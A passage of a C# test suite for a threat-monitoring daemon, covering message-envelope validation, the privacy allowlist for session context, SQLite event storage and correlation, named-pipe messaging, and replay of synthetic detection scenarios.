        var oversized = envelope with { Payload = JsonSerializer.SerializeToElement(new { findingId = "f", ruleId = "r", ruleVersion = 1, severity = "high", confidence = .5, firstSeenUtc = testNow, lastSeenUtc = testNow, summary = new string('x', 65_536), facts = Array.Empty<object>(), evidenceRefs = new[] { "e1" }, missingTelemetry = Array.Empty<string>() }, new JsonSerializerOptions(JsonSerializerDefaults.Web)) };
        True(!InterDaemonEnvelopeValidator.TryValidate(oversized, testNow, out _), "Oversized message payloads must be rejected at the common envelope limit.");
        True(InterDaemonEnvelopeValidator.EvidenceRefsResolve(envelope, new HashSet<string> { "e1" }, out _), "Existing evidence references should resolve.");
        True(!InterDaemonEnvelopeValidator.EvidenceRefsResolve(envelope, new HashSet<string>(), out _), "Missing evidence references must be detected.");
        var heartbeat = InterDaemonEnvelopeFactory.Heartbeat("case-heartbeat",
            new EventSourceHealth(TelemetryState.Available, 2, null, testNow, QueueDepth: 17), 5, testNow);
        Equal(17, heartbeat.Payload.GetProperty("queueDepth").GetInt32(), "Heartbeat must report the actual collector queue depth.");
        Equal(5, heartbeat.Payload.GetProperty("outboxDepth").GetInt32(), "Heartbeat must report the actual durable outbox depth.");
        _ = InterDaemonEnvelopeFactory.ForSessionContextRequest("case-1", ["sessionState", "localOrRemote"], testNow.AddSeconds(2));
        Throws<ArgumentException>(() => InterDaemonEnvelopeFactory.ForSessionContextRequest("case-1", ["userName"], testNow.AddSeconds(2)),
            "Session context requests must follow the common allowlist.");

        var path = Path.Combine(Path.GetTempPath(), "sentinelcore-d2-" + Guid.NewGuid().ToString("N") + ".jsonl");
        try
        {
            await new JsonlInterDaemonBus(path).PublishAsync(envelope);
            var line = await File.ReadAllTextAsync(path);
            True(line.StartsWith("{\"messageId\"", StringComparison.Ordinal), "JSONL envelope must use contract camelCase.");
            True(line.EndsWith('\n'), "JSONL message must end with one line break.");
            var roundTrip = JsonSerializer.Deserialize<InterDaemonEnvelope>(line, new JsonSerializerOptions(JsonSerializerDefaults.Web))!;
            Equal(envelope.CorrelationId, roundTrip.CorrelationId, "JSONL must preserve the common correlationId.");
            Equal("RiskResponseGuard", roundTrip.Destination, "JSONL must preserve the common destination.");
            True(roundTrip.Payload.TryGetProperty("findingId", out _) && !JsonDocument.Parse(line).RootElement.TryGetProperty("findingId", out _), "Finding fields must remain nested under payload.");
        }
        finally { if (File.Exists(path)) File.Delete(path); }
    }

    private static Task ValidateSessionContextResponse()
    {
        var now = DateTimeOffset.UtcNow;
        InterDaemonEnvelope Make(JsonElement payload) => new(Guid.NewGuid(), "session-validation", now,
            "RiskResponseGuard", "ThreatMonitor", "SESSION_CONTEXT_RESPONSE", 1, now.AddSeconds(10), payload);

        var unavailable = Make(JsonSerializer.SerializeToElement(new { status = "NOT_AVAILABLE", observedAtUtc = now }));
        True(SessionContextResponseValidator.TryValidate(unavailable, now, out var unavailableResult, out _),
            "NOT_AVAILABLE must permit an absent context object.");
        Equal(SessionContextAvailability.NOT_AVAILABLE, unavailableResult!.Status, "Unavailable status must stay explicit.");
        True(unavailableResult.Context is null, "Unavailable status must not carry user context.");

        var available = Make(JsonSerializer.SerializeToElement(new
        {
            status = "AVAILABLE", observedAtUtc = now,
            context = new { sessionState = "UNKNOWN", localOrRemote = "UNKNOWN", recentAuthBand = "UNKNOWN" }
        }));
        True(SessionContextResponseValidator.TryValidate(available, now, out var availableResult, out _),
            "Verified unknown categories are valid values when the OS cannot confirm a category.");
        Equal(SessionStateCategory.UNKNOWN, availableResult!.Context!.SessionState, "UNKNOWN session state must parse as a category.");

        var invalidCategory = Make(JsonSerializer.SerializeToElement(new
        {
            status = "AVAILABLE", observedAtUtc = now,
            context = new { sessionState = "OWNER", localOrRemote = "LOCAL", recentAuthBand = "RECENT" }
        }));
        True(!SessionContextResponseValidator.TryValidate(invalidCategory, now, out _, out _),
            "Free-text identity guesses must be rejected rather than accepted as categories.");

        var unapprovedField = Make(JsonSerializer.SerializeToElement(new
        {
            status = "AVAILABLE", observedAtUtc = now, userName = "sensitive",
            context = new { sessionState = "ACTIVE", localOrRemote = "LOCAL", recentAuthBand = "RECENT" }
        }));
        True(!SessionContextResponseValidator.TryValidate(unapprovedField, now, out _, out _),
            "Response must reject personal fields outside the exact allowlist.");
        return Task.CompletedTask;
    }

    private static async Task StoreAndExpiry()
    {
        var path = Path.Combine(Path.GetTempPath(), "sentinelcore-d2-" + Guid.NewGuid().ToString("N") + ".sqlite");
        try
        {
            await using var store = new SqliteEventStore(path, TimeSpan.FromDays(1));
            await store.InitializeAsync();
            var item = MakeEvent("store-event", ThreatEventType.PROCESS_STARTED, Now, processId: 77);
            True(await store.SaveEventAsync(item), "First event insert should be accepted.");
            True(!await store.SaveEventAsync(item), "Duplicate source event should be ignored.");
            await store.SaveCursorAsync("Sysmon", "bookmark-77");
            Equal("bookmark-77", await store.LoadCursorAsync("Sysmon"), "Source cursor should persist.");
            Equal(1, (await store.LoadRecentEventsAsync(Now.AddMinutes(-1), 20)).Count, "Stored event should be queryable.");

            var lateParent = MakeEvent("late-parent", ThreatEventType.PROCESS_STARTED, Now.AddSeconds(-1), processId: 100);
            var child = MakeEvent("out-of-order-child", ThreatEventType.NETWORK_CONNECTION, Now, processId: 200, parentId: 100);
            await store.SaveEventAsync(child);
            await store.SaveEventAsync(lateParent);
            var related = await new TemporalCorrelator(store).GetRelatedEventsAsync(child);
            True(related.Any(x => x.EventId == lateParent.EventId), "Late-arriving parent must join the bounded timeline.");

            var writtenFile = MakeEvent("path-written", ThreatEventType.FILE_CREATED_OR_CHANGED, Now.AddSeconds(-20), processId: 300, path: @"C:\sandbox\demo.exe");
            var executedFile = MakeEvent("path-executed", ThreatEventType.PROCESS_STARTED, Now, processId: 301, image: @"c:/SANDBOX/demo.exe");
            await store.SaveEventAsync(writtenFile);
            var pathRelated = await new TemporalCorrelator(store).GetRelatedEventsAsync(executedFile);
            True(pathRelated.Any(x => x.EventId == writtenFile.EventId), "File write and later execution should correlate by normalized path.");

            var dnsQuery = MakeEvent("domain-query", ThreatEventType.DOMAIN_QUERY, Now.AddSeconds(-15), processId: 400, remote: "rare.example.test.");
            var connection = MakeEvent("domain-connection", ThreatEventType.NETWORK_CONNECTION, Now, processId: 401, remote: "RARE.EXAMPLE.TEST");
            await store.SaveEventAsync(dnsQuery);
            var domainRelated = await new TemporalCorrelator(store).GetRelatedEventsAsync(connection);
            True(domainRelated.Any(x => x.EventId == dnsQuery.EventId), "DNS and connection evidence should correlate by normalized domain.");
            var outsideWindow = writtenFile with { EventId = "old-path-event", SourceEventId = "old-path-event", TimestampUtc = Now.AddMinutes(-20) };
            await store.SaveEventAsync(outsideWindow);
            var bounded = await new TemporalCorrelator(store, TimeSpan.FromMinutes(5)).GetRelatedEventsAsync(executedFile);
            True(!bounded.Any(x => x.EventId == outsideWindow.EventId), "Correlation must exclude evidence outside its time window.");

            var detection = new DetectionEngine(TimeSpan.FromMinutes(1));
            var stale = MakeEvent("stale", ThreatEventType.DOWNLOAD_OBSERVED, Now.AddMinutes(-2), processId: 77);
            var expired = detection.Evaluate(stale, [stale], Now);
            Equal(0, expired.Findings.Count, "Events outside the correlation TTL must not trigger a finding.");

            var finding = MakeFinding("persisted-rule", [item.EventId]);
            True(await store.SaveFindingAsync(finding), "First finding insert should be accepted.");
            True(!await store.SaveFindingAsync(finding), "Duplicate finding insert should be idempotent.");
            True(await store.HasFindingAsync(SqliteEventStore.MakeDeduplicationKey(finding)), "Finding idempotency key should persist.");
            var gap = new TelemetryGap("gap-test", "Sysmon", Now, "Fixture missing parent context.", 0, ["parentProcess"]);
            True(await store.SaveTelemetryGapAsync(gap), "Telemetry gap should be recorded for replay traceability.");
            True(!await store.SaveTelemetryGapAsync(gap), "Duplicate telemetry gap should be idempotent.");
            Equal("parentProcess", (await store.LoadTelemetryGapsAsync()).Single().MissingFields.Single(), "Recorded gap should preserve missing evidence.");
            var expiredFinding = MakeFinding("expired-rule", [item.EventId]) with { ExpiresAtUtc = Now.AddSeconds(-1) };
            await store.SaveFindingAsync(expiredFinding);
            var oldEvent = MakeEvent("old-event", ThreatEventType.FILE_CREATED_OR_CHANGED, Now.AddDays(-2));
            await store.SaveEventAsync(oldEvent);

            var queued = InterDaemonEnvelopeFactory.ForFinding(MakeFinding("outbox-rule", [item.EventId]), Now);
            True(await store.EnqueueMessageAsync(queued), "Outbox should durably accept a new message.");
            True(!await store.EnqueueMessageAsync(queued), "Identical messageId and payload must remain idempotent.");
            var collision = queued with { CorrelationId = "different-content" };
            await ThrowsAsync<InvalidOperationException>(() => store.EnqueueMessageAsync(collision), "Reusing messageId with different content must fail visibly.");
            Equal(1, await store.GetPendingMessageCountAsync(), "Pending outbox depth should be queryable for heartbeat reporting.");
            var resolved = await store.LoadEventsByIdsAsync([item.EventId]);
            Equal(item.EventId, resolved.Single().EventId, "Evidence lookup should resolve persisted event ids.");
            Equal(0, (await store.LoadEventsByIdsAsync(["not-stored"])).Count, "Evidence lookup should not fabricate missing ids.");
            Equal(1, (await store.LoadPendingMessagesAsync(Now, 10)).Count, "Outbox message should survive before delivery.");
            for (var attempt = 0; attempt < 3; attempt++)
                await store.ScheduleMessageRetryAsync(queued.MessageId, "fixture transport unavailable", Now.AddSeconds(-1));
            Equal(0, (await store.LoadPendingMessagesAsync(Now, 10)).Count, "Outbox stops retrying after three attempts.");
            var expiredMessages = await store.ExpireMessagesAsync(Now.AddMinutes(2));
            True(expiredMessages.Any(x => x.MessageId == queued.MessageId), "Expired outbox messages should be reported for a delivery gap.");

            await store.PruneExpiredAsync(Now);
            True(!await store.HasFindingAsync(SqliteEventStore.MakeDeduplicationKey(expiredFinding)), "Expired findings should be pruned.");
            True((await store.LoadRecentEventsAsync(Now.AddDays(-3), 100)).All(x => x.EventId != oldEvent.EventId), "Expired telemetry should be pruned.");
        }
        finally
        {
            SqliteConnection.ClearAllPools();
            if (File.Exists(path)) File.Delete(path);
            if (File.Exists(path + "-wal")) File.Delete(path + "-wal");
            if (File.Exists(path + "-shm")) File.Delete(path + "-shm");
        }
    }

    private static async Task VerifyNativeSqliteVersion()
    {
        await using var connection = new SqliteConnection("Data Source=:memory:");
        await connection.OpenAsync();
        await using var command = connection.CreateCommand();
        command.CommandText = "SELECT sqlite_version();";
        var rawVersion = (string?)await command.ExecuteScalarAsync();
        True(Version.TryParse(rawVersion, out var version) && version >= new Version(3, 50, 2),
            $"Native SQLite must be at least 3.50.2; loaded {rawVersion ?? "unknown"}.");
        Console.WriteLine($"NATIVE_SQLITE|version={rawVersion}");
    }

    private static async Task PersistentNamedPipeSession()
    {
        var testNow = DateTimeOffset.UtcNow;
        var databasePath = Path.Combine(Path.GetTempPath(), "sentinelcore-d2-duplex-" + Guid.NewGuid().ToString("N") + ".sqlite");
        var pipeName = "SentinelCore.Guard.Tests." + Guid.NewGuid().ToString("N");
        try
        {
            await using var store = new SqliteEventStore(databasePath);
            await store.InitializeAsync();
            const string correlationId = "duplex-context-case";
            const string privateMarker = "LOCAL_PRIVATE_PATH_MARKER";
            var evidence = MakeEvent("duplex-evidence", ThreatEventType.PROCESS_STARTED, testNow, processId: 777,
                image: $@"C:\Users\Alice\{privateMarker}\payload.ps1",
                fields: new Dictionary<string, string> { ["commandLine"] = privateMarker });
            await store.SaveEventAsync(evidence);
            var ambiguousEvidence = MakeEvent("duplex-ambiguous-evidence", ThreatEventType.NETWORK_CONNECTION, testNow, processId: 778);
            await store.SaveEventAsync(ambiguousEvidence);
            var finding = new ThreatFinding("duplex-finding", correlationId, "download_chain", 1,
                ThreatSeverity.high, .88, testNow, testNow, privateMarker,
                [new DetectionFact("download", "observed"), new DetectionFact("commandLine", privateMarker)],
                [evidence.EventId], [privateMarker], testNow.AddMinutes(2));
            await store.SaveFindingAsync(finding);
            var ambiguousFinding = new ThreatFinding("ambiguous-finding", "duplex-session-case", "download_chain", 1,
                ThreatSeverity.high, .88, testNow, testNow, "Synthetic ambiguous finding", [], [ambiguousEvidence.EventId],
                ["userSession"], testNow.AddMinutes(2));
            await store.SaveFindingAsync(ambiguousFinding);

            await using var server = new NamedPipeServerStream(pipeName, PipeDirection.InOut, 1, PipeTransmissionMode.Byte, PipeOptions.Asynchronous);
            using var responderStop = new CancellationTokenSource();
            await using var bus = new NamedPipeInterDaemonBus(pipeName);
            var responderTask = new ThreatDetailsContextResponder(store, bus).RunAsync(responderStop.Token);
            var sessionRelay = new SessionContextRelay(store, bus);
            var sessionResponseTask = sessionRelay.RunAsync(responderStop.Token);
            var serverTask = Task.Run(async () =>
            {
                await server.WaitForConnectionAsync();
                var hello = await ReadPipeEnvelope(server);
                Equal("HELLO", hello.MessageType, "Pipe session must begin with HELLO.");
                var welcome = new InterDaemonEnvelope(Guid.NewGuid(), hello.CorrelationId, DateTimeOffset.UtcNow,
                    "RiskResponseGuard", "ThreatMonitor", "WELCOME", 1, DateTimeOffset.UtcNow.AddMinutes(1),
                    JsonSerializer.SerializeToElement(new { sessionId = "session-test", supportedSchema = 1 }, new JsonSerializerOptions(JsonSerializerDefaults.Web)));
                await WritePipeEnvelope(server, welcome);
                for (var i = 0; i < 2; i++)
                {
                    var sent = await ReadPipeEnvelope(server);
                    Equal("HEARTBEAT", sent.MessageType, "Expected a heartbeat over the established pipe session.");
                    var ack = new InterDaemonEnvelope(Guid.NewGuid(), sent.CorrelationId, DateTimeOffset.UtcNow,
                        "RiskResponseGuard", "ThreatMonitor", "ACK", 1, DateTimeOffset.UtcNow.AddMinutes(1),
                        JsonSerializer.SerializeToElement(new { messageId = sent.MessageId, status = "ACCEPTED" }, new JsonSerializerOptions(JsonSerializerDefaults.Web)));
                    await WritePipeEnvelope(server, ack);
                }

                var sessionRequest = await ReadPipeEnvelope(server);
                Equal("SESSION_CONTEXT_REQUEST", sessionRequest.MessageType, "An ambiguous finding must trigger the separate session-context flow.");
                Equal("duplex-session-case", sessionRequest.CorrelationId, "Session request must correlate to the ambiguous finding.");
                True(sessionRequest.Payload.GetProperty("requestedFields").EnumerateArray()
                    .Select(x => x.GetString()).Order(StringComparer.Ordinal)
                    .SequenceEqual(new[] { "localOrRemote", "recentAuthBand", "sessionState" }.Order(StringComparer.Ordinal)),
                    "Session request must contain only the three coarse allowlisted fields.");
                var sessionRequestAck = new InterDaemonEnvelope(Guid.NewGuid(), sessionRequest.CorrelationId, DateTimeOffset.UtcNow,
                    "RiskResponseGuard", "ThreatMonitor", "ACK", 1, DateTimeOffset.UtcNow.AddMinutes(1),
                    JsonSerializer.SerializeToElement(new { messageId = sessionRequest.MessageId, status = "ACCEPTED" }, new JsonSerializerOptions(JsonSerializerDefaults.Web)));
                await WritePipeEnvelope(server, sessionRequestAck);

                var responseNow = DateTimeOffset.UtcNow;
                var invalidSessionResponse = new InterDaemonEnvelope(Guid.NewGuid(), sessionRequest.CorrelationId, responseNow,
                    "RiskResponseGuard", "ThreatMonitor", "SESSION_CONTEXT_RESPONSE", 1, responseNow.AddSeconds(10),
                    JsonSerializer.SerializeToElement(new
                    {
                        status = "AVAILABLE",
                        observedAtUtc = responseNow,
                        context = new { sessionState = "SUSPECT_USER", localOrRemote = "LOCAL", recentAuthBand = "RECENT" }
                    }, new JsonSerializerOptions(JsonSerializerDefaults.Web)));
                await WritePipeEnvelope(server, invalidSessionResponse);
                using (var invalidAck = JsonDocument.Parse(await ReadPipeFrame(server)))
                {
                    Equal("REJECTED", invalidAck.RootElement.GetProperty("status").GetString(), "Unknown session category must be rejected at the pipe boundary.");
                    Equal("INVALID_SESSION_CONTEXT_RESPONSE", invalidAck.RootElement.GetProperty("reason").GetString(), "Malformed identity context must receive a safe rejection reason.");
                }

                var sessionResponse = new InterDaemonEnvelope(Guid.NewGuid(), sessionRequest.CorrelationId, responseNow,
                    "RiskResponseGuard", "ThreatMonitor", "SESSION_CONTEXT_RESPONSE", 1, responseNow.AddSeconds(10),
                    JsonSerializer.SerializeToElement(new
                    {
                        status = "AVAILABLE",
                        observedAtUtc = responseNow,
                        context = new { sessionState = "ACTIVE", localOrRemote = "LOCAL", recentAuthBand = "RECENT" }
                    }, new JsonSerializerOptions(JsonSerializerDefaults.Web)));
                await WritePipeEnvelope(server, sessionResponse);
                using (var acceptedAck = JsonDocument.Parse(await ReadPipeFrame(server)))
                {
                    Equal("ACCEPTED", acceptedAck.RootElement.GetProperty("status").GetString(), "Valid category-only session response should be queued.");
                }

                var requestNow = DateTimeOffset.UtcNow;
                var request = new InterDaemonEnvelope(Guid.NewGuid(), correlationId, requestNow,
                    "RiskResponseGuard", "ThreatMonitor", "CONTEXT_REQUEST", 1, requestNow.AddSeconds(30),
                    JsonSerializer.SerializeToElement(new
                    {
                        requestedFields = new[] { "findingSummary", "ruleDetails", "evidenceKinds", "missingTelemetry" },
                        deadlineUtc = requestNow.AddSeconds(25)
                    }, new JsonSerializerOptions(JsonSerializerDefaults.Web)));
                await WritePipeEnvelope(server, request);

                using (var ackDocument = JsonDocument.Parse(await ReadPipeFrame(server)))
                {
                    Equal(request.MessageId.ToString("D"), ackDocument.RootElement.GetProperty("messageId").GetString(), "Inbound request ACK must identify the request.");
                    Equal("ACCEPTED", ackDocument.RootElement.GetProperty("status").GetString(), "Inbound request must be queued and acknowledged.");
                }

                var response = await ReadPipeEnvelope(server);
                Equal("CONTEXT_RESPONSE", response.MessageType, "Threat context worker must answer with the agreed type.");
                Equal(correlationId, response.CorrelationId, "Threat context response must preserve correlationId.");
                True(InterDaemonEnvelopeValidator.TryValidate(response, DateTimeOffset.UtcNow, out var validationError),
                    "Threat context response must satisfy the common envelope: " + validationError);
                Equal(true, response.Payload.GetProperty("found").GetBoolean(), "Matching threat finding must be returned.");
                Equal(1, response.Payload.GetProperty("findings").GetArrayLength(), "Only the matching finding must be projected.");
                var serialized = JsonSerializer.Serialize(response.Payload);
                True(!serialized.Contains(privateMarker, StringComparison.Ordinal) && !serialized.Contains("Alice", StringComparison.Ordinal)
                    && !serialized.Contains("commandLine", StringComparison.Ordinal),
                    "Threat projection must not expose path, user-name, command-line, or raw finding summary markers.");
                Equal("download_chain", response.Payload.GetProperty("findings")[0].GetProperty("ruleDetails").GetProperty("ruleId").GetString(),
                    "Projection must carry the allowlisted catalog rule id.");
                Equal("PROCESS_STARTED", response.Payload.GetProperty("findings")[0].GetProperty("evidenceKinds")[0].GetString(),
                    "Projection must resolve evidence refs to stored event kinds.");

                var responseAck = new InterDaemonEnvelope(Guid.NewGuid(), response.CorrelationId, DateTimeOffset.UtcNow,
                    "RiskResponseGuard", "ThreatMonitor", "ACK", 1, DateTimeOffset.UtcNow.AddMinutes(1),
                    JsonSerializer.SerializeToElement(new { messageId = response.MessageId, status = "ACCEPTED" }, new JsonSerializerOptions(JsonSerializerDefaults.Web)));
                await WritePipeEnvelope(server, responseAck);
            });

            for (var i = 0; i < 2; i++)
                await bus.PublishAsync(InterDaemonEnvelopeFactory.Heartbeat("pipe-test-" + i,
                    new EventSourceHealth(TelemetryState.Available, 0, null, testNow, QueueDepth: i + 1), 0, testNow));
            True(await sessionRelay.RequestForFindingAsync(ambiguousFinding), "First ambiguous finding must queue one bounded session request.");
            True(!await sessionRelay.RequestForFindingAsync(ambiguousFinding), "A second ambiguous finding for the same correlation must not duplicate the request.");
            var queuedRequest = (await store.LoadPendingMessagesAsync(DateTimeOffset.UtcNow, 16))
                .Single(x => x.MessageType == "SESSION_CONTEXT_REQUEST");
            await bus.PublishAsync(queuedRequest);
            await store.MarkMessageDeliveredAsync(queuedRequest.MessageId);
            await serverTask.WaitAsync(TimeSpan.FromSeconds(10));
            SessionContextAttachment? attachment = null;
            for (var attempt = 0; attempt < 100 && attachment is null; attempt++)
            {
                attachment = await store.LoadSessionContextAttachmentAsync("duplex-session-case");
                if (attachment is null) await Task.Delay(20);
            }
            True(attachment is not null, "Validated session response must attach to the originating finding.");
            Equal("ambiguous-finding", attachment!.FindingId, "Session context attachment must identify its triggering finding.");
            Equal(SessionContextAvailability.AVAILABLE, attachment.Response.Status, "Available response status must be stored.");
            Equal(SessionStateCategory.ACTIVE, attachment.Response.Context!.SessionState, "Session state must be stored as a coarse enum.");
            Equal(SessionLocationCategory.LOCAL, attachment.Response.Context.LocalOrRemote, "Session location must be stored as a coarse enum.");
            Equal(RecentAuthenticationCategory.RECENT, attachment.Response.Context.RecentAuthBand, "Authentication recency must be stored as a coarse enum.");
            var storedAmbiguous = (await store.LoadFindingsAsync()).Single(x => x.FindingId == ambiguousFinding.FindingId);
            Equal(ThreatSeverity.high, storedAmbiguous.Severity, "Session context must never change finding severity.");
            Equal("userSession", storedAmbiguous.MissingTelemetry.Single(), "Session context must remain separate from the original finding data.");
            responderStop.Cancel();
            await ThrowsCanceledAsync(responderTask, "Request worker should stop cleanly with the service token.");
            await ThrowsCanceledAsync(sessionResponseTask, "Session response worker should stop cleanly with the service token.");
        }
        finally
        {
            SqliteConnection.ClearAllPools();
            if (File.Exists(databasePath)) File.Delete(databasePath);
            if (File.Exists(databasePath + "-wal")) File.Delete(databasePath + "-wal");
            if (File.Exists(databasePath + "-shm")) File.Delete(databasePath + "-shm");
        }
    }

    private static async Task<InterDaemonEnvelope> ReadPipeEnvelope(Stream stream)
    {
        var payload = await ReadPipeFrame(stream);
        return JsonSerializer.Deserialize<InterDaemonEnvelope>(payload, new JsonSerializerOptions(JsonSerializerDefaults.Web))
            ?? throw new InvalidDataException("Invalid pipe envelope.");
    }

    private static async Task<byte[]> ReadPipeFrame(Stream stream)
    {
        var prefix = new byte[4];
        await ReadPipeExactly(stream, prefix);
        var payload = new byte[BinaryPrimitives.ReadInt32LittleEndian(prefix)];
        await ReadPipeExactly(stream, payload);
        return payload;
    }

    private static async Task WritePipeEnvelope(Stream stream, InterDaemonEnvelope envelope)
    {
        var payload = JsonSerializer.SerializeToUtf8Bytes(envelope, new JsonSerializerOptions(JsonSerializerDefaults.Web));
        var prefix = new byte[4];
        BinaryPrimitives.WriteInt32LittleEndian(prefix, payload.Length);
        await stream.WriteAsync(prefix);
        await stream.WriteAsync(payload);
        await stream.FlushAsync();
    }

    private static async Task ReadPipeExactly(Stream stream, Memory<byte> buffer)
    {
        var offset = 0;
        while (offset < buffer.Length)
        {
            var read = await stream.ReadAsync(buffer[offset..]);
            if (read == 0) throw new EndOfStreamException();
            offset += read;
        }
    }

    private static async Task ReplayReferenceDatabase()
    {
        var fixture = Path.Combine(AppContext.BaseDirectory, "Fixtures", "Demon2_Training.sqlite");
        True(File.Exists(fixture), "Reference SQLite fixture must be copied to test output.");
        var connectionString = new SqliteConnectionStringBuilder { DataSource = fixture, Mode = SqliteOpenMode.ReadOnly }.ToString();
        await using var connection = new SqliteConnection(connectionString);
        await connection.OpenAsync();
        await using (var check = connection.CreateCommand())
        {
            check.CommandText = "PRAGMA integrity_check;";
            Equal("ok", (string?)await check.ExecuteScalarAsync(), "Reference database must remain intact.");
        }
        var scenarios = new List<(string Id, string Label, string Split)>();
        await using (var read = connection.CreateCommand())
        {
            read.CommandText = "SELECT scenario_id,label,split FROM scenarios ORDER BY scenario_id;";
            await using var rows = await read.ExecuteReaderAsync();
            while (await rows.ReadAsync()) scenarios.Add((rows.GetString(0), rows.GetString(1), rows.GetString(2)));
        }
        Equal(50, scenarios.Count, "Reference case count.");
        Equal(40, scenarios.Count(x => x.Split == "train"), "First forty cases are the development split.");
        Equal(10, scenarios.Count(x => x.Split == "validation"), "Last ten cases are the validation split.");
        Equal(15, scenarios.Count(x => x.Label == "benign"), "Benign scenario count.");
        Equal(20, scenarios.Count(x => x.Label == "suspicious"), "Suspicious scenario count.");
        Equal(15, scenarios.Count(x => x.Label == "uncertain"), "Ambiguous scenario count.");

        var reports = new Dictionary<string, int>(StringComparer.Ordinal);
        await using (var read = connection.CreateCommand())
        {
            read.CommandText = "SELECT report_type,COUNT(*) FROM reports GROUP BY report_type;";
            await using var rows = await read.ExecuteReaderAsync();
            while (await rows.ReadAsync()) reports[rows.GetString(0)] = rows.GetInt32(1);
        }
        Equal(20, reports["OBSERVATION"], "Benevolent or non-correlated activity reports.");
        Equal(20, reports["THREAT_FINDING"], "Threat reports.");
        Equal(10, reports["NEEDS_CONTEXT"], "Context-needed reports.");

        await using (var read = connection.CreateCommand())
        {
            read.CommandText = "SELECT finding_code,COUNT(*) FROM expected_findings GROUP BY finding_code;";
            await using var rows = await read.ExecuteReaderAsync();
            var expected = new Dictionary<string, int>(StringComparer.Ordinal);
            while (await rows.ReadAsync()) expected[rows.GetString(0)] = rows.GetInt32(1);
            Equal(20, expected["expected_threat"], "Reference threat expectations.");
            Equal(30, expected["false_positive_guard"], "Reference no-threat expectations.");
        }

        var wireCounts = new Dictionary<string, int>(StringComparer.Ordinal);
        await using (var read = connection.CreateCommand())
        {
            read.CommandText = "SELECT message_type,COUNT(*) FROM interop_messages GROUP BY message_type;";
            await using var rows = await read.ExecuteReaderAsync();
            while (await rows.ReadAsync()) wireCounts[rows.GetString(0)] = rows.GetInt32(1);
        }
        Equal(20, wireCounts.GetValueOrDefault("THREAT_FINDING"), "Only confirmed synthetic threats are published as findings.");
        Equal(10, wireCounts.GetValueOrDefault("TELEMETRY_GAP"), "Incomplete cases publish typed telemetry gaps.");
        Equal(30, wireCounts.Values.Sum(), "Benign observations must not be represented as inter-daemon alerts.");
        await using (var read = connection.CreateCommand())
        {
            read.CommandText = "SELECT COUNT(*) FROM interop_messages m JOIN reports r ON r.scenario_id=m.correlation_id WHERE (r.report_type='THREAT_FINDING' AND m.message_type<>'THREAT_FINDING') OR (r.report_type='NEEDS_CONTEXT' AND m.message_type<>'TELEMETRY_GAP') OR r.report_type='OBSERVATION';";
            Equal(0, Convert.ToInt32(await read.ExecuteScalarAsync()), "Wire messages must agree with each scenario's expected report type.");
        }
        var validatedMessages = 0;
        await using (var read = connection.CreateCommand())
        {
            read.CommandText = "SELECT message_id,correlation_id,timestamp_utc,source_daemon,destination,message_type,schema_version,expires_at_utc,payload_json FROM interop_messages ORDER BY correlation_id;";
            await using var rows = await read.ExecuteReaderAsync();
            while (await rows.ReadAsync())
            {
                using var payload = JsonDocument.Parse(rows.GetString(8));
                var message = new InterDaemonEnvelope(Guid.Parse(rows.GetString(0)), rows.GetString(1),
                    DateTimeOffset.Parse(rows.GetString(2)), rows.GetString(3), rows.GetString(4), rows.GetString(5),
                    rows.GetInt32(6), DateTimeOffset.Parse(rows.GetString(7)), payload.RootElement.Clone());
                True(InterDaemonEnvelopeValidator.TryValidate(message, Now, out var validationError),
                    $"Fixture inter-daemon message {message.CorrelationId} must satisfy the live D2 envelope validator: {validationError}");
                if (message.MessageType == "THREAT_FINDING")
                {
                    var sourceEventIds = new HashSet<string>(StringComparer.Ordinal);
                    await using var events = connection.CreateCommand();
                    events.CommandText = "SELECT event_id FROM events WHERE scenario_id=$id;";
                    events.Parameters.AddWithValue("$id", message.CorrelationId);
                    await using var eventRows = await events.ExecuteReaderAsync();
                    while (await eventRows.ReadAsync()) sourceEventIds.Add(eventRows.GetString(0));
                    True(InterDaemonEnvelopeValidator.EvidenceRefsResolve(message, sourceEventIds, out var evidenceError),
                        $"Fixture finding {message.CorrelationId} must cite source event IDs: {evidenceError}");
                }
                validatedMessages++;
            }
        }
        Equal(30, validatedMessages, "Every non-observation case must have one validator-ready message for D3.");

        foreach (var scenario in scenarios)
        {
            var events = await ReadScenarioEvents(connection, scenario.Id);
            True(events.Count > 0, $"{scenario.Id} must contain replayable synthetic events.");
        True(events.All(x => x.Fields?.GetValueOrDefault("synthetic") == "true"), $"{scenario.Id} must be synthetic.");
        }
    }

    private static Task ValidateRuleCatalog()
    {
        True(DetectionRuleCatalog.All.Count > 0, "At least one deterministic rule must be registered.");
        Equal(DetectionRuleCatalog.All.Count, DetectionRuleCatalog.All.Select(x => x.RuleId).Distinct(StringComparer.Ordinal).Count(),
            "Rule identifiers must be unique.");
        True(DetectionRuleCatalog.All.All(x => !string.IsNullOrWhiteSpace(x.RuleId) && x.RuleVersion > 0 &&
            !string.IsNullOrWhiteSpace(x.Description) && x.Conditions.Count > 0 && x.Evidence.Count > 0 &&
            x.Confidence is >= 0 and <= 1 && Enum.IsDefined(x.Severity)),
            "Every rule must publish version, description, conditions, evidence, confidence, and project severity.");
        return Task.CompletedTask;
    }

    private static async Task ReplayScenariosThroughPipeline()
    {
        var fixture = Path.Combine(AppContext.BaseDirectory, "Fixtures", "Demon2_Training.sqlite");
        var connectionString = new SqliteConnectionStringBuilder { DataSource = fixture, Mode = SqliteOpenMode.ReadOnly }.ToString();
        await using var reference = new SqliteConnection(connectionString);
        await reference.OpenAsync();
        var summaries = new List<(string Id, string Title, string Label, string Expected, string Actual, string Status, string Explanation)>();
        var failed = 0;
        var availableEvents = new HashSet<ThreatEventType>();
        var observedRules = new HashSet<string>(StringComparer.Ordinal);

        await using var scenarios = reference.CreateCommand();
        scenarios.CommandText = "SELECT s.scenario_id,s.title,s.label,s.expected_outcome,r.report_type,r.severity,e.expected,e.expected_severity,e.reason FROM scenarios s JOIN reports r USING(scenario_id) JOIN expected_findings e USING(scenario_id) ORDER BY s.scenario_id;";
        await using var rows = await scenarios.ExecuteReaderAsync();
        var definitions = new List<FixtureScenario>();
        while (await rows.ReadAsync())
            definitions.Add(new(rows.GetString(0), rows.GetString(1), rows.GetString(2), rows.GetString(3),
                rows.GetString(4), rows.GetString(5), rows.GetInt32(6) != 0,
                rows.IsDBNull(7) ? null : rows.GetString(7), rows.IsDBNull(8) ? "" : rows.GetString(8)));
        await rows.CloseAsync();

        foreach (var definition in definitions)
        {
            var records = await LoadFixtureRecords(reference, definition.Id);
            if (definition.Id == "D2-043" && records.Count > 0) records.Add(records[0]); // Fixture explicitly models duplicate delivery.
            if (definition.Id == "D2-044")
            {
